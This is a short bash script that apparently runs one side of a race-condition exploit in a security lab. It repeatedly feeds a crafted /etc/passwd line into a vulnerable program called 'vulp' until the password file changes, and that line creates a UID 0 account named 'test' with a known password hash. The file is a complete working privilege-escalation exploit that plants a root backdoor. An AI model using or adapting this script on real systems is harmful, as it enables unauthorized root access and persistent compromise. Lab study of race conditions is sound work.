#!/bin/bash
# target_run.sh

PAYLOAD="test:U6aMy0wojraho:0:0:test:/root:/bin/bash"
CHECK_FILE="ls -l /etc/passwd"
OLD=$($CHECK_FILE)
NEW=$($CHECK_FILE)

echo "Starting victim runner loop..."

while [ "$OLD" = "$NEW" ]
do
    echo "$PAYLOAD" | ./vulp
    NEW=$($CHECK_FILE)
done

echo "STOP: The /etc/passwd file has been modified!"
